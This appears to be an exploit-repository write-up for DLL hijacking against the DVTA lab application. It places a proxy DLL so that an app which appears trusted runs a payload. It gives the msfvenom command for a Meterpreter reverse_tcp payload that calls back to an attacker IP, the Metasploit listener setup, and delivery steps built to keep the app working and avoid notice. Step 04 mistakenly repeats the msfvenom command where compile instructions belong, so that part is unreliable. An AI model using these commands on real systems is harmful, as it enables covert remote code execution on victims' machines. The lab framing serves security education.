# DLL Hijacking via Proxy DLL Injection into a Trusted Executable (DVTA)

**Affected Application:** Windows All
**Severity:** Medium
**Author:** @AdminGhost
**License:** Educational Use Only

**Platforms:** Windows
**Architectures:** x86-64
**Vulnerability Types:** RCE
**Attack Vector:** Local
**Outcomes:** RCE

---

## Executive Summary
DLL Hijacking exploits the Windows DLL search order by placing a malicious proxy DLL in a location the target executable checks before the legitimate library. The proxy DLL forwards all legitimate function calls to the real DLL while silently executing an attacker-controlled payload, ensuring the application continues to function normally. This technique allows for remote code execution under the trust context of a legitimate, potentially signed executable.

## Technical Description
Windows resolves DLL dependencies by searching a predefined set of directories in order (application directory, System32, Windows directory, etc.). When an application does not specify an absolute path and does not validate the integrity or signature of loaded DLLs, an attacker who can write to an earlier search path location can substitute a malicious DLL.

## Prerequisites
- Attacker Requirements: Write access to the target application directory; ability to run ProcMon or equivalent for DLL load analysis; tooling, SharpDLLProxy for proxy DLL generation, msfvenom for payload generation, a Metasploit listener for callback
- Environmental Conditions: Target machine must be running Windows; application must load DLLs without absolute path or integrity checks; no application whitelisting enforcement on the specific directory

## Test Environment
```
Windows machine (attacker) with Metasploit Framework; Windows target machine running DVTA (Damn Vulnerable Thick Application); isolated lab network
```

## Environment Setup
Tools and Dependencies:
ProcMon (Sysinternals), DLL load monitoring
SharpDLLProxy, proxy DLL and C++ stub generation
msfvenom, payload generation
Metasploit Framework (msfconsole), listener and session handling
MinGW-w64 or MSVC, compiling the proxy DLL
DVTA, vulnerable target application

## Step-by-Step Reproduction

### Step 01: DLL Identification
**Action:**
Launch DVTA or any legitimate exe on the target and attach ProcMon with filter: Process Name is DVTA.exe and Result is NAME NOT FOUND, identify DLLs the application searches for but cannot locate

**Expected Outcome:**
Suitable DLL identified for injection

### Step 02: SharpDLLProxy Launch and setup
**Action:**
Select a suitable candidate DLL (one that exists in System32 but is searched in the application directory first)
Run SharpDLLProxy against the legitimate DLL to generate export forwarding stubs and a C++ proxy template:
  SharpDLLProxy.exe --dll C:\Windows\System32\target.dll --payload payload.bin


**Expected Outcome:**
Payload Dll created

### Step 03: Msfvenom command
**Action:**
Generate the Meterpreter payload with msfvenom:
  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f raw -o payload.bin


**Expected Outcome:**
Payload injection command created

### Step 04: DLL compiling
**Action:**
Generate the Meterpreter payload with msfvenom:
  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f raw -o payload.bin


**Expected Outcome:**
A payload dll compiled with attacker server callback

### Step 05: Attacker Machine Setup
**Action:**
Place the compiled malicious proxy DLL into DVTA's application directory
Start the Metasploit listener:
  use exploit/multi/handler
   set payload windows/x64/meterpreter/reverse_tcp
   set LHOST <attacker_ip>
   set LPORT 4444
   run


**Expected Outcome:**
Listener started correctly on attacker machine

### Step 06: Delivery
**Action:**
Have the target user launch DVTA, the proxy DLL loads, payload executes, and a Meterpreter session opens


**Expected Outcome:**
The Exploit Launches and listener gets rce into victim machine.

## Success Indicator
A reverse shell callback is received on the attacker's listener; the target application launches and operates normally without errors or crashes.

## Known Failure Modes
Application crashes if function forwarding is misconfigured; DLL is not loaded if the search path is not correctly exploited; EDR/AV detection if the payload is not obfuscated; execution fails if the target directory is not writable.

## Demonstration Video
- URL: https://youtu.be/HR9wDrf3laM
- Description: End to End working and demonstration of DVTA Based DLL Hijack

## Screenshot Evidence
### ProcessMonitor Filters
![ProcessMonitor Filters](https://raw.githubusercontent.com/DC-Arsenal/Arsenal-Payloads/main/DLL-Hijacking-via-Proxy-DLL-Injection-into-a-Trusted-Executable-DVTA/screenshots/image_2026-12-21_213054296.png)

### Successfull RCE
![Successfull RCE](https://raw.githubusercontent.com/DC-Arsenal/Arsenal-Payloads/main/DLL-Hijacking-via-Proxy-DLL-Injection-into-a-Trusted-Executable-DVTA/screenshots/image_2026-12-21_213141679.png)

## References & Citations
- **[PAPER]** Microsoft Security Advisory 2269637, Insecure Library Loading; itm4n's research on DLL hijacking in Windows environments 

